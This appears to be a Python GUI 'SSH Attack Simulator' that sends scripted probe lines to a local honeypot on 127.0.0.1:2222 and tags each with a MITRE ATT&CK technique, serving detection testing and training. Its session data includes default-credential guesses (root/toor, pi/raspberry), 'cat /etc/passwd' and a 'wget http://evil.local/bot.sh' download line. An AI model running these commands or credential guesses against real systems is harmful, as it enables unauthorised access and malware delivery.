import ctypes
import socket
import threading
import time
import tkinter as tk
from collections import Counter
from datetime import datetime
from tkinter import ttk

NAVY = "#1B365D"
NAVY_HOVER = "#264B82"
PALE_BLUE = "#E6F0FA"
WHITE = "#FFFFFF"
TEXT_DARK = "#102A43"
BORDER_BLUE = "#B8CDE2"
ACCENT_RED = "#B02A37"
ACCENT_RED_ACTIVE = "#8E222C"

HOST = "127.0.0.1"
PORT = 2222

# Each probe maps the exact line sent, its type, and the MITRE ATT&CK technique it simulates
SESSIONS = [
    {
        "name": "Session 1 — Brute Force + Root Default Creds",
        "steps": [
            ("admin", "auth_user", "T1110.001 (Password Guessing)"),
            ("wrongpass1", "auth_pass", "T1110.001 (Password Guessing)"),
            ("admin", "auth_user", "T1110.001 (Password Guessing)"),
            ("12345", "auth_pass", "T1110.001 (Password Guessing)"),
            ("root", "auth_user", "T1078.001 (Default Accounts)"),
            ("toor", "auth_pass", "T1078.001 (Default Accounts)"),
            ("whoami", "shell_cmd", "T1082 (System Information Discovery)"),
            ("uname -a", "shell_cmd", "T1082 (System Information Discovery)"),
            ("wget http://evil.local/bot.sh", "shell_cmd", "T1105 (Ingress Tool Transfer)"),
            ("exit", "shell_exit", "T1059 (Session Close)"),
        ],
    },
    {
        "name": "Session 2 — Default Pi Creds + File Discovery",
        "steps": [
            ("ubuntu", "auth_user", "T1110 (Brute Force)"),
            ("qwerty", "auth_pass", "T1110 (Brute Force)"),
            ("pi", "auth_user", "T1078.001 (Default Accounts)"),
            ("raspberry", "auth_pass", "T1078.001 (Default Accounts)"),
            ("ls -la", "shell_cmd", "T1083 (File and Directory Discovery)"),
            ("cat /etc/passwd", "shell_cmd", "T1082 (System Information Discovery)"),
            ("exit", "shell_exit", "T1059 (Session Close)"),
        ],
    },
]


class AttackSimulatorGUI:
    def __init__(self, root: tk.Tk) -> None:
        self.root = root
        self.root.title("SSH Attack Simulator (Attacker)")
        self.root.geometry("760x660+810+40")
        self.root.minsize(780, 520)

        self.sent_var = tk.StringVar(value="0")
        self.sessions_var = tk.StringVar(value="0")
        self.target_var = tk.StringVar(value=f"{HOST}:{PORT}")
        self.status_var = tk.StringVar(value="Ready. Make sure the Honeypot is activated, then click Launch.")

        self.is_attacking = False
        self.history: list[dict] = []

        self._configure_styles()
        self._build_ui()

    def _configure_styles(self) -> None:
        style = ttk.Style()
        style.theme_use("clam")
        self.root.configure(bg=PALE_BLUE)

        style.configure("TFrame", background=PALE_BLUE)
        style.configure(
            "TLabelframe",
            background=WHITE,
            bordercolor=BORDER_BLUE,
            relief="solid",
            borderwidth=1,
        )
        style.configure(
            "TLabelframe.Label",
            background=WHITE,
            foreground=NAVY,
            font=("Segoe UI", 10, "bold"),
        )
        style.configure("Header.TLabel", background=NAVY, foreground=WHITE, font=("Segoe UI", 15, "bold"))
        style.configure("CardTitle.TLabel", background=WHITE, foreground="#5C6F82", font=("Segoe UI", 9, "bold"))
        style.configure("CardVal.TLabel", background=WHITE, foreground=NAVY, font=("Segoe UI", 18, "bold"))
        style.configure("Status.TLabel", background=PALE_BLUE, foreground=NAVY, font=("Segoe UI", 9, "bold"))

        style.configure(
            "Treeview",
            background=WHITE,
            foreground=TEXT_DARK,
            fieldbackground=WHITE,
            rowheight=26,
            font=("Segoe UI", 9),
        )
        style.configure(
            "Treeview.Heading",
            background=NAVY,
            foreground=WHITE,
            font=("Segoe UI", 9, "bold"),
            padding=5,
        )
        style.map("Treeview.Heading", background=[("active", NAVY_HOVER)])

    def _build_ui(self) -> None:
        # Title Bar
        header_bar = tk.Frame(self.root, bg=NAVY, padx=20, pady=14)
        header_bar.pack(fill=tk.X)

        ttk.Label(header_bar, text="SSH Attack Simulator — Red-Team Console", style="Header.TLabel").pack(side=tk.LEFT)

        tk.Button(
            header_bar,
            text="Clear Results",
            bg="#D6E4F0",
            fg=NAVY,
            activebackground=WHITE,
            activeforeground=NAVY,
            font=("Segoe UI", 9, "bold"),
            relief="flat",
            padx=12,
            pady=5,
            cursor="hand2",
            command=self.clear_results,
        ).pack(side=tk.RIGHT)

        # Full-width horizontal launch button right below title bar
        self.launch_btn = tk.Button(
            self.root,
            text=f"Launch Simulated Attacks  (Target: {HOST}:{PORT})",
            bg=ACCENT_RED,
            fg=WHITE,
            activebackground=ACCENT_RED_ACTIVE,
            activeforeground=WHITE,
            font=("Segoe UI", 11, "bold"),
            relief="flat",
            pady=10,
            cursor="hand2",
            command=self.start_attack,
        )
        self.launch_btn.pack(fill=tk.X)

        main = ttk.Frame(self.root, padding=16)
        main.pack(fill=tk.BOTH, expand=True)

        # Metric Cards
        cards = ttk.Frame(main)
        cards.pack(fill=tk.X, pady=(0, 12))
        for i in range(3):
            cards.columnconfigure(i, weight=1)

        self._make_card(cards, 0, "PAYLOADS SENT", self.sent_var)
        self._make_card(cards, 1, "SESSIONS COMPLETED", self.sessions_var)
        self._make_card(cards, 2, "TARGET ENDPOINT", self.target_var)

        # Middle split: Techniques Fired + Payloads Sent
        mid = ttk.Frame(main)
        mid.pack(fill=tk.X, pady=(0, 12))
        mid.columnconfigure(0, weight=1)
        mid.columnconfigure(1, weight=1)

        ttp_frame = ttk.LabelFrame(mid, text="Simulated MITRE ATT&CK Techniques", padding=8)
        ttp_frame.grid(row=0, column=0, sticky="nsew", padx=(0, 6))
        self.ttp_tree = ttk.Treeview(ttp_frame, columns=("ttp", "count"), show="headings", height=5)
        self.ttp_tree.heading("ttp", text="Technique")
        self.ttp_tree.heading("count", text="Hits")
        self.ttp_tree.column("ttp", width=310, anchor="w")
        self.ttp_tree.column("count", width=60, anchor="center", stretch=False)
        self.ttp_tree.pack(fill=tk.BOTH, expand=True)

        payload_frame = ttk.LabelFrame(mid, text="Payloads Fired (Most Frequent)", padding=8)
        payload_frame.grid(row=0, column=1, sticky="nsew", padx=(6, 0))
        self.payload_tree = ttk.Treeview(payload_frame, columns=("payload", "count"), show="headings", height=5)
        self.payload_tree.heading("payload", text="Payload / Command")
        self.payload_tree.heading("count", text="Count")
        self.payload_tree.column("payload", width=310, anchor="w")
        self.payload_tree.column("count", width=60, anchor="center", stretch=False)
        self.payload_tree.pack(fill=tk.BOTH, expand=True)

        # Bottom Live Attack Log
        log_frame = ttk.LabelFrame(main, text="Attack Activity Log (Newest First)", padding=8)
        log_frame.pack(fill=tk.BOTH, expand=True, pady=(0, 8))

        cols = ("time", "session", "payload", "ttp", "status")
        self.log_tree = ttk.Treeview(log_frame, columns=cols, show="headings", height=10)
        self.log_tree.heading("time", text="Time")
        self.log_tree.heading("session", text="Session")
        self.log_tree.heading("payload", text="Payload Sent")
        self.log_tree.heading("ttp", text="Technique")
        self.log_tree.heading("status", text="Result")

        self.log_tree.column("time", width=90, anchor="center", stretch=False)
        self.log_tree.column("session", width=110, anchor="center", stretch=False)
        self.log_tree.column("payload", width=220, anchor="w")
        self.log_tree.column("ttp", width=250, anchor="w")
        self.log_tree.column("status", width=140, anchor="center", stretch=False)

        scroll = ttk.Scrollbar(log_frame, orient=tk.VERTICAL, command=self.log_tree.yview)
        self.log_tree.configure(yscrollcommand=scroll.set)
        self.log_tree.pack(side=tk.LEFT, fill=tk.BOTH, expand=True)
        scroll.pack(side=tk.RIGHT, fill=tk.Y)

        self.log_tree.tag_configure("shell_cmd", background="#FFF5F5", foreground="#B02A37")
        self.log_tree.tag_configure("error", background="#FFE5E5", foreground="#8E222C")
        self.log_tree.tag_configure("normal", background=WHITE, foreground=TEXT_DARK)

        ttk.Label(main, textvariable=self.status_var, style="Status.TLabel").pack(anchor="w")

    def _make_card(self, parent: ttk.Frame, col: int, title: str, var: tk.StringVar) -> None:
        pad = (0, 6) if col == 0 else ((6, 0) if col == 2 else (6, 6))
        card = tk.Frame(parent, bg=WHITE, highlightbackground=BORDER_BLUE, highlightthickness=1, padx=14, pady=10)
        card.grid(row=0, column=col, sticky="ew", padx=pad)
        ttk.Label(card, text=title, style="CardTitle.TLabel").pack(anchor="w")
        ttk.Label(card, textvariable=var, style="CardVal.TLabel").pack(anchor="w")

    def start_attack(self) -> None:
        if self.is_attacking:
            return
        self.is_attacking = True
        self.launch_btn.configure(text="Launching Simulated Attacks...", state="disabled")
        self.status_var.set(f"Connecting to {HOST}:{PORT}...")
        threading.Thread(target=self._run_attacks, daemon=True).start()

    def _run_attacks(self) -> None:
        completed = 0
        for idx, session in enumerate(SESSIONS, start=1):
            label = f"Session {idx}"
            try:
                with socket.create_connection((HOST, PORT), timeout=4) as sock:
                    sock.settimeout(2.0)
                    time.sleep(0.1)
                    for payload, kind, ttp in session["steps"]:
                        sock.sendall((payload + "\n").encode("utf-8"))
                        time.sleep(0.15)
                        self.history.append({
                            "time": datetime.now().strftime("%H:%M:%S"),
                            "session": label,
                            "payload": payload,
                            "ttp": ttp,
                            "status": "Sent",
                            "tag": "shell_cmd" if kind == "shell_cmd" else "normal",
                        })
                        self.root.after(0, self._refresh_views, completed)
                completed += 1
            except OSError as exc:
                self.history.append({
                    "time": datetime.now().strftime("%H:%M:%S"),
                    "session": label,
                    "payload": "CONNECTION FAILED",
                    "ttp": "N/A",
                    "status": f"Offline ({exc.errno})",
                    "tag": "error",
                })
                self.root.after(0, self._refresh_views, completed)
                break

        self.root.after(0, self._finish_attack, completed)

    def _refresh_views(self, completed: int) -> None:
        for tree in (self.ttp_tree, self.payload_tree, self.log_tree):
            for item in tree.get_children():
                tree.delete(item)

        self.sent_var.set(str(len([h for h in self.history if h["status"] == "Sent"])))
        self.sessions_var.set(str(completed))

        ttp_counts = Counter(h["ttp"] for h in self.history if h["ttp"] != "N/A")
        payload_counts = Counter(h["payload"] for h in self.history if h["status"] == "Sent")

        for ttp, count in ttp_counts.most_common():
            self.ttp_tree.insert("", tk.END, values=(ttp, count))

        for payload, count in payload_counts.most_common(10):
            self.payload_tree.insert("", tk.END, values=(payload, count))

        for h in reversed(self.history):
            self.log_tree.insert(
                "",
                tk.END,
                values=(h["time"], h["session"], h["payload"], h["ttp"], h["status"]),
                tags=(h["tag"],),
            )

    def _finish_attack(self, completed: int) -> None:
        self.is_attacking = False
        self.launch_btn.configure(
            text=f"Launch Simulated Attacks  (Target: {HOST}:{PORT})",
            state="normal",
        )
        self._refresh_views(completed)
        if completed == len(SESSIONS):
            self.status_var.set(
                f"Done! Completed {completed} session(s). Check the Honeypot TTP Dashboard for live detections."
            )
        else:
            self.status_var.set(
                f"Could not reach {HOST}:{PORT}. Click 'Activate Honeypot' in dashboard.py first."
            )

    def clear_results(self) -> None:
        self.history.clear()
        self._refresh_views(0)
        self.status_var.set("Results cleared. Ready to launch simulated attacks.")


if __name__ == "__main__":
    try:
        ctypes.windll.shcore.SetProcessDpiAwareness(1)
    except (AttributeError, OSError):
        pass

    root = tk.Tk()
    app = AttackSimulatorGUI(root)
    root.mainloop()
